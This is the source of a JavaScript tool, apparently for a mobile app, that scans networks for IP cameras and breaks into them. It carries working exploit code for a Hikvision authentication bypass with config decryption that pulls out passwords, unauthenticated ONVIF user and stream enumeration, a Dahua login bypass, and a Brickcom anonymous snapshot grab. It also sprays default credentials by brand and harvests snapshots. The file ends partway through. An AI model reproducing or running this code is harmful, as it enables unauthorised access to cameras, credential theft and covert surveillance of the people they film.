// camera.js v4 — Network Camera Recon & Exploitation
// Professional-grade: Hikvision backdoor, ONVIF unauth, Dahua NetKeyboard,
// Brickcom anonymous, RTSP probe, credential spray, snapshot/stream extraction.
'use strict';

(function() {
  const VERSION = '4.0.0';

  /* ============================================================
     ENVIRONMENT
     ============================================================ */
  const IS_NATIVE = () => !!(window.Capacitor && window.Capacitor.isNativePlatform && window.Capacitor.isNativePlatform());
  const HTTP_PLUGIN = () => IS_NATIVE() ? window.Capacitor?.Plugins?.CapacitorHttp : null;
  const WIFI_PLUGIN = () => IS_NATIVE() ? window.Capacitor?.Plugins?.CapacitorCommunityWifi : null;

  /* ============================================================
     CONFIGURATION
     ============================================================ */
  const CONFIG = {
    SCAN: {
      TIMEOUT_MS: 1200,
      CONCURRENCY: 32,
      PORT_80_ONLY: true,
    },
    HTTP: {
      DEFAULT_TIMEOUT_MS: 2500,
      LONG_TIMEOUT_MS: 6000,
      MAX_RETRIES: 1,
    },
    CREDENTIALS: {
      MAX_ATTEMPTS: 30,
      DELAY_MS: 100,
    },
    SNAPSHOT: {
      TIMEOUT_MS: 4000,
    },
    RTSP: {
      PORTS: [554, 8554, 10554],
      PROBE_TIMEOUT_MS: 1500,
    },
    ONVIF: {
      PORTS: [80, 8000, 8080, 8899, 5000],
      TIMEOUT_MS: 3000,
    },
  };

  /* ============================================================
     CREDENTIALS DATABASE
     Organized by brand with frequency-ordered defaults.
     ============================================================ */
  const CREDENTIALS_BY_BRAND = {
    hikvision: [['admin','12345'],['admin','123456'],['admin','admin'],['admin','admin123'],['admin','12345678'],['admin','888888'],['admin','password']],
    dahua:     [['admin','admin'],['admin',''],['888888','888888'],['666666','666666'],['admin','123456'],['admin','888888'],['admin','password']],
    axis:      [['root','pass'],['root',''],['root','root'],['admin','admin']],
    foscam:    [['admin',''],['admin','admin'],['admin','123456'],['admin','12345']],
    dlink:     [['admin','admin'],['admin',''],['admin','1234'],['root','admin']],
    tplink:    [['admin','admin'],['admin',''],['admin','1234']],
    reolink:   [['admin',''],['admin','admin'],['admin','123456']],
    amcrest:   [['admin','admin'],['admin','123456'],['admin','password']],
    vivotek:   [['root',''],['root','root'],['admin','admin']],
    xiongmai:  [['admin',''],['admin','admin'],['admin','123456'],['default',''],['root','']],
    brickcom:  [['admin','admin'],['admin',''],['root','root']],
    generic:   [['admin','admin'],['admin',''],['admin','1234'],['admin','12345'],['admin','123456'],['admin','password'],['admin','admin123'],['admin','admin888'],['root','root'],['root',''],['root','12345'],['user','user'],['guest','guest'],['test','test'],['service','service'],['administrator','administrator']],
  };

  /* ============================================================
     BRAND FINGERPRINT SIGNATURES
     ============================================================ */
  const BRAND_SIGNATURES = [
    { brand: 'Hikvision', re: /hikvision|hik|webcomponent/i,       type: 'camera' },
    { brand: 'Dahua',     re: /dahua|dvr|nvr|dh-|amcrest/i,       type: 'camera' },
    { brand: 'Amcrest',   re: /amcrest/i,                          type: 'camera' },
    { brand: 'Axis',      re: /axis|axis-cgi/i,                    type: 'camera' },
    { brand: 'Foscam',    re: /foscam/i,                           type: 'camera' },
    { brand: 'D-Link',    re: /d-link|dlink/i,                     type: 'camera' },
    { brand: 'TP-Link',   re: /tp-link|tplink|tapo/i,             type: 'camera' },
    { brand: 'Reolink',   re: /reolink/i,                          type: 'camera' },
    { brand: 'Vivotek',   re: /vivotek/i,                          type: 'camera' },
    { brand: 'Xiongmai',  re: /uc-httpd|xiongmai|^xm$|xc-/i,      type: 'camera' },
    { brand: 'Brickcom',  re: /brickcom/i,                         type: 'camera' },
    { brand: 'Netwave',   re: /netwave/i,                          type: 'camera' },
    { brand: 'Panasonic', re: /panasonic|wj-/i,                    type: 'camera' },
    { brand: 'Sony',      re: /sony|snc-/i,                        type: 'camera' },
    { brand: 'Bosch',     re: /bosch/i,                            type: 'camera' },
    { brand: 'Hikvision NVR', re: /nvr|ds-76|ds-77/i,             type: 'nvr' },
  ];

  /* ============================================================
     HTTP CLIENT — CapacitorHttp with retries
     ============================================================ */
  class HttpClient {
    constructor() {
      this.stats = { requests: 0, success: 0, errors: 0, totalMs: 0 };
    }

    /**
     * @param {string} method - 'GET'|'POST'|'PUT'|'HEAD'
     * @param {string} url
     * @param {object} [opts]
     * @returns {Promise<{ok:boolean,status:number,headers:object,data:any,error?:string,ms:number}>}
     */
    async request(method, url, opts = {}) {
      const start = performance.now();
      const timeout = opts.timeout || CONFIG.HTTP.DEFAULT_TIMEOUT_MS;
      const retries = opts.retries ?? CONFIG.HTTP.MAX_RETRIES;
      const headers = opts.headers || {};
      const data = opts.data;

      const H = HTTP_PLUGIN();
      let lastErr = null;

      for (let attempt = 0; attempt <= retries; attempt++) {
        try {
          let res;
          if (H) {
            const fn = H[method.toLowerCase()] || H.get;
            res = await fn({
              url, headers, data,
              connectTimeout: timeout,
              readTimeout: timeout,
            });
          } else {
            // Web fallback (limited by CORS)
            res = await fetch(url, {
              method: method.toUpperCase(),
              headers,
              body: data,
              mode: 'no-cors',
            });
          }

          const ms = Math.round(performance.now() - start);
          this.stats.requests++;
          this.stats.totalMs += ms;

          const ok = res.status >= 200 && res.status < 400;
          if (ok) this.stats.success++; else this.stats.errors++;

          return {
            ok,
            status: res.status || 0,
            headers: res.headers || {},
            data: res.data ?? '',
            ms,
          };
        } catch (e) {
          lastErr = e;
          if (attempt < retries) {
            await new Promise(r => setTimeout(r, 200 * (attempt + 1)));
            continue;
          }
        }
      }

      this.stats.requests++;
      this.stats.errors++;
      const ms = Math.round(performance.now() - start);
      return { ok: false, status: 0, headers: {}, data: '', error: lastErr?.message || 'request failed', ms };
    }
  }

  /* ============================================================
     AES HELPER — for Hikvision config decryption
     ============================================================ */
  class AesHelper {
    static async ecbDecrypt(ciphertext, keyBytes) {
      try {
        const key = await crypto.subtle.importKey('raw', keyBytes, { name: 'AES-CBC' }, false, ['decrypt']);
        const iv = new Uint8Array(16);
        const out = new Uint8Array(ciphertext.length);
        for (let i = 0; i + 16 <= ciphertext.length; i += 16) {
          try {
            const dec = await crypto.subtle.decrypt({ name: 'AES-CBC', iv }, key, ciphertext.slice(i, i + 16));
            out.set(new Uint8Array(dec), i);
          } catch (e) { return null; }
        }
        return out;
      } catch (e) { return null; }
    }

    static async cbcDecrypt(ciphertext, keyBytes, ivBytes) {
      try {
        const key = await crypto.subtle.importKey('raw', keyBytes, { name: 'AES-CBC' }, false, ['decrypt']);
        const dec = await crypto.subtle.decrypt({ name: 'AES-CBC', iv: ivBytes }, key, ciphertext);
        return new Uint8Array(dec);
      } catch (e) { return null; }
    }
  }

  /* ============================================================
     HIKVISION EXPLOIT — CVE-2017-7921
     Magic auth bypass + config decrypt
     ============================================================ */
  class HikvisionExploit {
    constructor(http) {
      this.http = http;
      this.MAGIC_AUTH = 'YWRtaW46MTEK'; // base64("admin:123\n")
      this.AES_KEYS = [
        new Uint8Array([0x4C,0x38,0x36,0x39,0x34,0x37,0x36,0x46,0x4A,0x33,0x37,0x33,0x48,0x47,0x46,0x37]),
        new Uint8Array(16),
        new Uint8Array(16).fill(0xFF),
        new Uint8Array(16).fill(0xAA),
      ];
    }

    async tryMagicAuth(ip, log) {
      const endpoints = [
        { path: `/onvif-http/snapshot?auth=${this.MAGIC_AUTH}`, kind: 'snapshot' },
        { path: `/ISAPI/Streaming/channels/101/picture?auth=${this.MAGIC_AUTH}`, kind: 'snapshot' },
        { path: `/Security/users?auth=${this.MAGIC_AUTH}`, kind: 'users' },
        { path: `/System/configurationFile?auth=${this.MAGIC_AUTH}`, kind: 'config' },
        { path: `/System/deviceInfo?auth=${this.MAGIC_AUTH}`, kind: 'info' },
      ];
      for (const ep of endpoints) {
        const r = await this.http.request('GET', `http://${ip}${ep.path}`, { timeout: CONFIG.HTTP.LONG_TIMEOUT_MS });
        if (r.ok && r.status === 200 && r.data) {
          log(`    ✓ ${ep.kind} via magic auth`, 'ok');
          if (ep.kind === 'snapshot') return { technique: 'HIKVISION_BACKDOOR', snapshot: { path: ep.path, data: r.data }, kind: 'snapshot' };
          if (ep.kind === 'config') {
            const creds = await this.decryptConfig(r.data, log);
            if (creds?.length) return { technique: 'HIKVISION_BACKDOOR', creds, kind: 'config' };
          }
        }
      }
      return null;
    }

    async decryptConfig(rawData, log) {
      const bytes = typeof rawData === 'string'
        ? Uint8Array.from(atob(rawData), c => c.charCodeAt(0))
        : new Uint8Array(rawData);

      for (const key of this.AES_KEYS) {
        const dec = await AesHelper.ecbDecrypt(bytes, key);
        if (!dec || dec.length < 4) continue;
        const magic = String.fromCharCode(dec[0], dec[1], dec[2], dec[3]);
        if (magic !== 'SWKH') continue;
        const text = new TextDecoder().decode(dec).replace(/\0/g, '');
        const users = [...text.matchAll(/<userName>([^<]+)/gi)].map(m => m[1]);
        const passes = [...text.matchAll(/<password>([^<]+)/gi)].map(m => m[1]);
        if (users.length) {
          const accounts = users.map((u, i) => ({ user: u, pass: passes[i] || '' }));
          log(`    ✓ config decrypted: ${accounts.map(a => a.user+':'+a.pass).join(', ')}`, 'ok');
          return accounts;
        }
      }
      return null;
    }
  }

  /* ============================================================
     ONVIF EXPLOIT — CVE-2025-65856 / 65857
     Unauthenticated SOAP endpoints
     ============================================================ */
  class OnvifExploit {
    constructor(http) {
      this.http = http;
      this.headers = { 'Content-Type': 'application/soap+xml; charset=utf-8' };
    }

    soap(xml) { return `<?xml version="1.0" encoding="UTF-8"?>
<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope">
  <s:Body>${xml}</s:Body>
</s:Envelope>`; }

    async tryPort(ip, port, log) {
      const base = `http://${ip}:${port}/onvif/device_service`;

      const infoRes = await this.http.request('POST', base, {
        headers: this.headers,
        data: this.soap('<tds:GetDeviceInformation xmlns:tds="http://www.onvif.org/ver10/device/wsdl"/>'),
        timeout: CONFIG.ONVIF.TIMEOUT_MS,
      });
      if (!infoRes.ok || infoRes.status !== 200) return null;

      const info = this.parseDeviceInfo(infoRes.data);
      log(`    ✓ ONVIF on :${port} — ${info.manufacturer} ${info.model}`, 'ok');

      const usersRes = await this.http.request('POST', base, {
        headers: this.headers,
        data: this.soap('<tds:GetUsers xmlns:tds="http://www.onvif.org/ver10/device/wsdl"/>'),
        timeout: CONFIG.ONVIF.TIMEOUT_MS,
      });
      const users = this.parseUsers(usersRes.data);
      if (users.length) log(`    ✓ users: ${users.join(', ')}`, 'ok');

      const profRes = await this.http.request('POST', base, {
        headers: this.headers,
        data: this.soap('<trt:GetProfiles xmlns:trt="http://www.onvif.org/ver10/media/wsdl"/>'),
        timeout: CONFIG.ONVIF.TIMEOUT_MS,
      });
      const profiles = this.parseProfiles(profRes.data);
      const token = profiles[0] || 'profile1';

      const snapUriRes = await this.http.request('POST', base, {
        headers: this.headers,
        data: this.soap(`<trt:GetSnapshotUri xmlns:trt="http://www.onvif.org/ver10/media/wsdl"><trt:ProfileToken>${token}</trt:ProfileToken></trt:GetSnapshotUri>`),
        timeout: CONFIG.ONVIF.TIMEOUT_MS,
      });
      const snapshotUri = this.parseUri(snapUriRes.data);

      const streamUriRes = await this.http.request('POST', base, {
        headers: this.headers,
        data: this.soap(`<trt:GetStreamUri xmlns:trt="http://www.onvif.org/ver10/media/wsdl"><trt:StreamSetup><trt:Stream>RTP-Unicast</trt:Stream><trt:Transport><trt:Protocol>RTSP</trt:Protocol></trt:Transport></trt:StreamSetup><trt:ProfileToken>${token}</trt:ProfileToken></trt:GetStreamUri>`),
        timeout: CONFIG.ONVIF.TIMEOUT_MS,
      });
      const streamUri = this.parseUri(streamUriRes.data);

      // CVE-2025-65857 — RTSP URI may contain hardcoded creds
      let rtspCreds = null;
      if (streamUri) {
        const m = streamUri.match(/rtsp:\/\/([^:]+):([^@]+)@/);
        if (m) { rtspCreds = { user: m[1], pass: m[2] }; log(`    ✓ RTSP creds leaked: ${m[1]}:${m[2]}`, 'ok'); }
      }

      return { port, manufacturer: info.manufacturer, model: info.model, firmware: info.firmware, users, profiles, snapshotUri, streamUri, rtspCreds };
    }

    parseDeviceInfo(xml) {
      const t = typeof xml === 'string' ? xml : '';
      return {
        manufacturer: (t.match(/<tds:Manufacturer>([^<]+)/) || [])[1] || '?',
        model: (t.match(/<tds:Model>([^<]+)/) || [])[1] || '?',
        firmware: (t.match(/<tds:FirmwareVersion>([^<]+)/) || [])[1] || '?',
        serial: (t.match(/<tds:SerialNumber>([^<]+)/) || [])[1] || '?',
      };
    }

    parseUsers(xml) {
      const t = typeof xml === 'string' ? xml : '';
      return [...t.matchAll(/<tds:Username>([^<]+)/g)].map(m => m[1]);
    }

    parseProfiles(xml) {
      const t = typeof xml === 'string' ? xml : '';
      return [...t.matchAll(/<trt:Profiles[^>]*token="([^"]+)"/g)].map(m => m[1]);
    }

    parseUri(xml) {
      const t = typeof xml === 'string' ? xml : '';
      const m = t.match(/<trt:Uri>([^<]+)/);
      return m ? m[1] : null;
    }
  }

  /* ============================================================
     DAHUA EXPLOIT — CVE-2021-33044 / 33045
     NetKeyboard auth bypass + source address spoof
     ============================================================ */
  class DahuaExploit {
    constructor(http) { this.http = http; }

    async tryBypass(ip, log) {
      const payload = JSON.stringify({
        id: 1, method: 'global.login',
        params: {
          authorityType: 'Default',
          clientType: 'NetKeyboard',
          loginType: 'Direct',
          password: 'Not Used',
          passwordType: 'Default',
          userName: 'admin',
        },
        session: 0,
      });
      const r = await this.http.request('POST', `http://${ip}/RPC2_Login`, {
        headers: { 'Content-Type': 'application/json' },
        data: payload,
        timeout: 3000,
      });
      if (!r.ok) return null;
      try {
        const j = JSON.parse(r.data);
        if (j.result === true && j.session) {
          log(`    ✓ Dahua bypass: session=${j.session.slice(0,16)}...`, 'ok');
          return { session: j.session, keepAlive: j.params?.keepAliveInterval, cookie: `session=${j.session}` };
        }
      } catch (e) {}
      return null;
    }
  }

  /* ============================================================
     BRICKCOM EXPLOIT — CVE-2026-50245
     Anonymous /ONVIF snapshot
     ============================================================ */
  class BrickcomExploit {
    constructor(http) { this.http = http; }
    async tryAnonymousSnapshot(ip, log) {
      const r = await this.http.request('GET', `http://${ip}/ONVIF`, { timeout: 2500 });
      if (r.ok && r.status === 200 && r.data) {
        log(`    ✓ Brickcom /ONVIF anonymous snapshot`, 'ok');
        return { snapshot: { path: '/ONVIF', data: r.data } };
      }
      return null;
    }
  }

  /* ============================================================
     RTSP PROBE
     ============================================================ */
  class RtspProbe {
    constructor(http) { this.http = http; }
    async probe(ip, log) {
      const open = [];
      for (const port of CONFIG.RTSP.PORTS) {
        const r = await this.http.request('GET', `http://${ip}:${port}/`, { timeout: CONFIG.RTSP.PROBE_TIMEOUT_MS });
        if (r.status && r.status !== 0) {
          open.push(port);
          log(`    ✓ RTSP port ${port} open`, 'ok');
        }
      }
      return open;
    }
  }

  /* ============================================================
     CREDENTIAL SPRAY — brand-aware
     ============================================================ */
  class CredentialSpray {
    constructor(http) { this.http = http; }

    async spray(ip, brand, log, onProgress) {
      const key = (brand || 'generic').toLowerCase();
      const brandList = CREDENTIALS_BY_BRAND[key] || [];
      const genericList = CREDENTIALS_BY_BRAND.generic;
      const seen = new Set();
      const list = [];
      for (const c of [...brandList, ...genericList]) {
        const k = c.join(':');
        if (!seen.has(k)) { seen.add(k); list.push(c); }
      }
      log(`    testing ${Math.min(list.length, CONFIG.CREDENTIALS.MAX_ATTEMPTS)} combos...`, 'info');

      for (let i = 0; i < list.length && i < CONFIG.CREDENTIALS.MAX_ATTEMPTS; i++) {
        const [user, pass] = list[i];
        if (onProgress) onProgress(i + 1, list.length, user, pass);
        const auth = btoa(`${user}:${pass}`);
        const r = await this.http.request('GET', `http://${ip}/`, {
          headers: { 'Authorization': `Basic ${auth}` },
          timeout: 2000,
          retries: 0,
        });
        if (r.ok && r.status === 200) {
          log(`    ✓ ${user}:${pass || '(empty)'}`, 'ok');
          return { user, pass };
        }
        await new Promise(res => setTimeout(res, CONFIG.CREDENTIALS.DELAY_MS));
      }
      return null;
    }
  }

  /* ============================================================
     SNAPSHOT / STREAM EXTRACTION
     ============================================================ */
  class SnapshotFetcher {
    constructor(http) {
      this.http = http;
      this.PATHS = [
        '/onvif-http/snapshot',
        '/cgi-bin/snapshot.cgi',
        '/snapshot.jpg',
        '/jpg/image.jpg',
        '/ISAPI/Streaming/channels/101/picture',
        '/axis-cgi/jpg/image.cgi',
        '/tmpfs/auto.jpg',
        '/image/jpeg.cgi',
        '/videostream.cgi?snapshot=1',
        '/cgi-bin/snapshot.cgi?channel=1',
        '/snap.jpg',
        '/live/snapshot.jpg',
        '/SDK/webLanguage',
      ];
    }

    async fetch(ip, port, creds, cookie, log) {
      const headers = {};
      if (creds) headers['Authorization'] = 'Basic ' + btoa(`${creds.user}:${creds.pass}`);
      if (cookie) headers['Cookie'] = cookie;

      for (const path of this.PATHS) {
        const url = `http://${ip}:${port}${path}`;
        const r = await this.http.request('GET', url, { headers, timeout: CONFIG.SNAPSHOT.TIMEOUT_MS, retries: 0 });
        if (r.ok && r.status === 200 && r.data) {
          log(`    ✓ snapshot: ${path}`, 'ok');
          return { path, url, data: r.data };
        }
      }
      return null;
    }
  }

  /* =========
